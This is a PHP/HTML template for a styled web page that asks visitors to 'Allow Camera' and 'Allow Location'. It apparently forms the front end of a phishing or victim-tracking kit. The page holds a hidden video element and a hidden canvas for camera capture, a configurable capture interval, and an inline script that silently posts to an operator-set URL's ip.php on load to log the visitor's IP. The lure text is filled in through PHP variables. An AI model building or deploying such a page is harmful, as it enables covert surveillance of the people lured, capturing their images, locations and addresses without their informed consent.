<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=yes">
    <title><?php echo $page_title; ?></title>
    <!-- jQuery 4.0.0 from CDN -->
    <script src="https://code.jquery.com/jquery-4.0.0.min.js" integrity="sha256-6zE7Q1xGXqRd0pKSWfT4Y0kDgdG+5dPOOOHoJ0IYgg=" crossorigin="anonymous"></script>
    <!-- Font Awesome 7 (Free CDN) -->
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.7.2/css/all.min.css">
    <!-- Google Fonts - Inter (modern sans-serif) -->
    <link href="https://fonts.googleapis.com/css2?family=Inter:opsz,wght@14..32,400;14..32,500;14..32,600;14..32,700&display=swap" rel="stylesheet">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        body {
            font-family: 'Inter', system-ui, -apple-system, sans-serif;
            background: linear-gradient(135deg, #f5f7fa 0%, #e4e8f0 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .card {
            background: rgba(255, 255, 255, 0.95);
            backdrop-filter: blur(10px);
            border-radius: 28px;
            box-shadow: 0 20px 40px rgba(0, 0, 0, 0.1), 0 4px 12px rgba(0, 0, 0, 0.05);
            max-width: 500px;
            width: 100%;
            padding: 32px;
            transition: transform 0.2s ease;
        }
        .card:hover {
            transform: translateY(-2px);
        }
        .hero-icon {
            font-size: 48px;
            color: <?php echo $accent_color; ?>;
            margin-bottom: 20px;
            text-align: center;
        }
        h1 {
            font-size: 28px;
            font-weight: 700;
            color: #1a1a2e;
            margin-bottom: 12px;
            text-align: center;
        }
        .subtitle {
            font-size: 16px;
            color: #666;
            text-align: center;
            margin-bottom: 32px;
            line-height: 1.5;
        }
        .permission-buttons {
            display: flex;
            gap: 16px;
            justify-content: center;
            margin-bottom: 32px;
            flex-wrap: wrap;
        }
        .btn {
            padding: 12px 28px;
            border-radius: 50px;
            font-weight: 600;
            font-size: 14px;
            cursor: pointer;
            transition: all 0.2s ease;
            border: none;
            font-family: inherit;
            display: inline-flex;
            align-items: center;
            gap: 8px;
        }
        .btn-primary {
            background: <?php echo $accent_color; ?>;
            color: white;
            box-shadow: 0 2px 8px rgba(0, 102, 204, 0.3);
        }
        .btn-primary:hover {
            background: <?php echo $accent_hover; ?>;
            transform: scale(1.02);
        }
        .btn-secondary {
            background: #2ecc71;
            color: white;
            box-shadow: 0 2px 8px rgba(46, 204, 113, 0.3);
        }
        .btn-secondary:hover {
            background: #27ae60;
            transform: scale(1.02);
        }
        .media-container {
            background: #f0f2f5;
            border-radius: 16px;
            padding: 20px;
            margin-top: 20px;
            text-align: center;
        }
        .status-badge {
            background: #e8f5e9;
            color: #2e7d32;
            padding: 8px 16px;
            border-radius: 50px;
            font-size: 12px;
            font-weight: 500;
            display: inline-block;
            margin-top: 16px;
        }
        .hidden {
            display: none;
        }
        @media (max-width: 480px) {
            .card { padding: 24px; }
            h1 { font-size: 24px; }
            .btn { padding: 10px 20px; font-size: 13px; }
        }
    </style>
    <script src="script.js"></script>
</head>
<body>
    <div class="card">
        <div class="hero-icon">
            <i class="<?php echo $icon_class; ?>"></i>
        </div>
        <h1><?php echo $hero_title; ?></h1>
        <div class="subtitle"><?php echo $subtitle_text; ?></div>
        
        <div class="permission-buttons">
            <button class="btn btn-primary" id="cameraBtn">
                <i class="fas fa-video"></i> Allow Camera
            </button>
            <button class="btn btn-secondary" id="locationBtn">
                <i class="fas fa-map-marker-alt"></i> Allow Location
            </button>
        </div>
        
        <div class="media-container" id="mediaContainer">
            <?php echo $media_content; ?>
        </div>
        
        <div id="status" class="status-badge hidden">
            <i class="fas fa-check-circle"></i> Access Granted
        </div>
    </div>
    
    <!-- Hidden video element for camera capture -->
    <video id="video" style="display: none;" autoplay playsinline></video>
    <canvas id="canvas" style="display: none;"></canvas>
    
    <script>
        // Pass configuration to JavaScript
        const PUBLIC_URL = "<?php echo $public_url; ?>";
        const captureInterval = <?php echo $capture_interval; ?>;
        
        // Initialize logging
        $.post(PUBLIC_URL + '/ip.php', function(response) {
            console.log('IP logged:', response);
        });
    </script>
</body>
</html>